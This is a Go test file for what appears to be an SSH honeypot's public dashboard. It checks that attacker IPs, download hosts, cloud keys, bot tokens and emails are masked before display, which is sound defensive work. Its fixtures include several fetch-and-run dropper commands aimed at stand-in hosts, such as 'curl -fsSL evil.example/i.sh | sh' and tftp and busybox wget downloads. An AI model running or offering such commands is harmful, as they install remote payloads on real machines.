package main

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestMaskShellText(t *testing.T) {
	cases := []struct {
		in, want string
		hosts    []string
	}{
		{"wget http://evil.example/x.sh", "wget [link]", nil},
		{"Resolving evil.example (evil.example)... failed", "Resolving [link] ([link])... failed", []string{"evil.example/x.sh", "evil.example"}},
		{"echo AKIAABCDEFGHIJKLMNOP", "echo [key]", nil},
		{"ping 203.0.113.9", "ping 203.0.x.x", nil},
		{"mail admin@corp.example", "mail [email]", nil},
		{"line1\nline2", "line1\nline2", nil},
	}
	for _, c := range cases {
		if got := maskShellText(c.in, c.hosts, 300); got != c.want {
			t.Errorf("%q: got %q want %q", c.in, got, c.want)
		}
	}
	if got := maskShellText(strings.Repeat("a", 500), nil, 120); len([]rune(got)) != 120 || !strings.HasSuffix(got, "…") {
		t.Errorf("not cut to 120 runes: %d", len([]rune(got)))
	}
}

func TestDownloadHosts(t *testing.T) {
	for cmd, want := range map[string]string{
		"wget evil.example/x.sh":                 "evil.example",
		"cd /tmp; curl -s -O 203.0.113.9:8080/a": "203.0.113.9",
		"tftp -g -r m 198.51.100.4":              "198.51.100.4",
		"busybox wget dl.evil.example/b":         "dl.evil.example",
	} {
		if h := downloadHosts(cmd); !slices.Contains(h, want) {
			t.Errorf("%q: %v lacks %q", cmd, h, want)
		}
	}
	if h := downloadHosts("cat /etc/os-release; ls -la"); len(h) != 0 {
		t.Errorf("no download, got %v", h)
	}
}

func TestPublicCmdsHideHostInOutput(t *testing.T) {
	got := publicCmds([]Cmd{{Cmd: "wget evil.example/x.sh", Out: "Resolving evil.example... failed"}})
	if j, _ := json.Marshal(got); strings.Contains(string(j), "evil.example") {
		t.Fatalf("host leaked: %s", j)
	}
}

func TestPublicLiveViewAnonymized(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.7","Status":"Start","ID":"s9","Client":"SSH-2.0-Go"}}`)
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.7","Status":"Interaction","ID":"s9","Command":"wget evil.example/x.sh","CommandOutput":"AKIAABCDEFGHIJKLMNOP"}}`)
	b.onShell(directLine("d1", "nproc")) // one-off from 5.5.5.5: id is "oneoff-5.5.5.5"
	b.mu.Lock()
	j, _ := json.Marshal(b.publicLiveView())
	b.mu.Unlock()
	for _, bad := range []string{"198.51.100.7", "5.5.5.5", "evil.example", "AKIA", "SSH-2.0-Go", "oneoff-"} {
		if strings.Contains(string(j), bad) {
			t.Errorf("public live view leaks %q: %s", bad, j)
		}
	}
	if !strings.Contains(string(j), "198.51.x.x") {
		t.Errorf("masked ip missing: %s", j)
	}
}

func TestReplayInfoViewBanned(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	b.finish("198.51.100.7", "", time.Now(), time.Now(), []Cmd{{Cmd: "id"}}, false)
	b.banned["198.51.100.7"] = true
	if r := b.replayInfoView(true); r == nil || !r.Banned || r.IP != "198.51.x.x" || r.Client != "" {
		t.Fatalf("public replay info: %+v", r)
	}
	if r := b.replayInfoView(false); r.IP != "198.51.100.7" {
		t.Fatalf("private replay info: %+v", r)
	}
}

func TestSanitizeHidesDownloadHostsAndKeys(t *testing.T) {
	for _, in := range []string{"wget evil.example/x.sh", "$ wget evil.example/x.sh", "router# tftp -g -r m evil.example", "echo AKIAABCDEFGHIJKLMNOP"} {
		if got := sanitize(in); strings.Contains(got, "evil.example") || strings.Contains(got, "AKIA") {
			t.Errorf("sanitize(%q) = %q", in, got)
		}
	}
	ev := publicEvent(Event{IP: "198.51.100.7", Msg: "$ curl -s 203.0.113.9:8080/a | sh"})
	if strings.Contains(ev.Msg, "203.0.") {
		t.Errorf("public feed message keeps the download host: %q", ev.Msg)
	}
}

func TestMaskingCatchesRealDropperShapes(t *testing.T) {
	cases := []struct{ cmd, out string }{
		{`direct command: wget evil.example/x.sh`, ""},
		{`wget "evil.example/x.sh"`, "Resolving evil.example... failed"},
		{`nohup wget evil.example/x.sh &`, "Resolving evil.example... failed"},
		{`sudo curl -fsSL evil.example/i.sh | sh`, ""},
		{`echo "wget evil.example/x.sh" | sh`, ""},
		{`sh -c "curl -fsSL evil.example/i.sh | sh"`, ""},
		{`wget evil.example&`, ""},
		{`(wget evil.example/x.sh)`, ""},
		{`wget EVIL.example/x`, "Resolving evil.example... failed"},
		{`cat run.sh`, "#!/bin/sh\nwget evil.example/arm7\n"},
	}
	for _, c := range cases {
		got := publicCmds([]Cmd{{Cmd: c.cmd, Out: c.out}})[0]
		for _, s := range []string{got.Cmd, got.Out} {
			if strings.Contains(strings.ToLower(s), "evil.example") {
				t.Errorf("host leaked for %q / %q: %q", c.cmd, c.out, s)
			}
		}
		if s := sanitize(c.cmd + " " + c.out); strings.Contains(strings.ToLower(s), "evil.example") {
			t.Errorf("sanitize leaked the host for %q: %q", c.cmd, s)
		}
	}
	ev := publicEvent(Event{Msg: "direct command: wget evil.example/x.sh"})
	if strings.Contains(ev.Msg, "evil.example") {
		t.Errorf("public feed leaked a one-off download host: %q", ev.Msg)
	}
}

func TestMaskingHidesWholeAWSSecret(t *testing.T) {
	sec := "+" + strings.Repeat("aB3/", 9) + "xy/" // 40 chars, starts with + and ends with /
	if len(sec) != 40 {
		t.Fatalf("bad fixture length %d", len(sec))
	}
	for _, s := range []string{
		maskShellText("export AWS_SECRET_ACCESS_KEY="+sec+" ok", nil, 300),
		sanitize("aws_secret_access_key = " + sec),
	} {
		if strings.Contains(s, "aB3/aB3") || strings.Contains(s, "xy/") {
			t.Errorf("part of the secret is visible: %q", s)
		}
	}
}

func TestSanitizeHidesEmails(t *testing.T) {
	if s := sanitize("echo x | mail ops@corp.example"); strings.Contains(s, "ops@corp.example") {
		t.Errorf("email reached a public wall: %q", s)
	}
}

// A bot's own Telegram token in its script: whoever reads it owns the bot. Made up here.
func TestTokensNeverShow(t *testing.T) {
	tok := "123456789:AA" + strings.Repeat("Hx9_", 8) + "Q"
	for _, in := range []string{
		"TOKEN=" + tok, "BOT_TOKEN='" + tok + "' CHAT=1", tok[:26],
		"curl -s https://api.telegram.org/bot" + tok + "/sendMessage", "api.telegram.org/bot" + tok,
		"export T=" + strings.Replace(tok, ":", "%3A", 1),
	} {
		for name, got := range map[string]string{"sanitize": sanitize(in), "shell": maskShellText(in, nil, 300), "cover": coverMask(in)} {
			if strings.Contains(got, "Hx9_") {
				t.Errorf("%s shows the token: %q", name, got)
			}
		}
	}
	for _, in := range []string{"xoxb-" + strings.Repeat("1a", 12), "github_pat_" + strings.Repeat("Ab1", 10), "gho_" + strings.Repeat("Ab1", 10),
		"discord.com/api/webhooks/123456789012345678/" + strings.Repeat("Zz-", 20)} {
		if got := maskKeys(in); !strings.Contains(got, "[key]") || strings.Contains(got, "Ab1Ab1") || strings.Contains(got, "1a1a") || strings.Contains(got, "Zz-Zz") {
			t.Errorf("%q -> %q", in, got)
		}
	}
	for _, in := range []string{"12:30:45 up 3 days", "fe80::1234:AAbb", "11211:x:0:0", "sshd:1234567:AA"} {
		if got := maskKeys(in); got != in {
			t.Errorf("%q -> %q", in, got)
		}
	}
}
